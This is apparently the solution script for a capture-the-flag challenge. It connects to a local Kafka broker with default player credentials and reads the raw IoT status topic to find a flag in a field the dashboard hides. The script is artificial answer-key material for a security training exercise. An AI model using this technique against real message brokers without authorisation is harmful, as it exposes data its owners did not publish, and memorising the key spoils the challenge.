#!/usr/bin/env python3
"""
Solution — Challenge 0: Signal Brut
Read a device field the dashboard never renders.

The dashboard forwards only the fields it draws. Raw camp.iot.status messages
carry extra metadata: every WEATHER-STN-01 record has a 'calibration_id' field
that holds the flag. Consume the topic directly to see it.

Usage:
  pip install kafka-python-ng
  python solve_signal.py [broker] [username] [password]
  (defaults: localhost:19092, player, camp2026)
"""

import json
import sys

from kafka import KafkaConsumer

BROKER   = sys.argv[1] if len(sys.argv) > 1 else "localhost:19092"
USER     = sys.argv[2] if len(sys.argv) > 2 else "player"
PASSWORD = sys.argv[3] if len(sys.argv) > 3 else "camp2026"

_SASL = dict(
    security_protocol="SASL_PLAINTEXT",
    sasl_mechanism="SCRAM-SHA-256",
    sasl_plain_username=USER,
    sasl_plain_password=PASSWORD,
)


def main() -> None:
    print(f"[*] Connecting to {BROKER} as '{USER}'")
    consumer = KafkaConsumer(
        "camp.iot.status",
        bootstrap_servers=BROKER,
        auto_offset_reset="earliest",
        enable_auto_commit=False,
        group_id="solver-0-signal",
        consumer_timeout_ms=6_000,
        value_deserializer=lambda v: json.loads(v.decode("utf-8", "replace")),
        **_SASL,
    )

    print("[*] Scanning camp.iot.status for hidden fields ...")
    for msg in consumer:
        record = msg.value
        cal = record.get("calibration_id")
        if cal and str(cal).startswith("DCI{"):
            print(f"\n  [offset={msg.offset}] {record['unit']} → calibration_id")
            print(f"\n[FLAG] {cal}")
            break

    consumer.close()


if __name__ == "__main__":
    main()
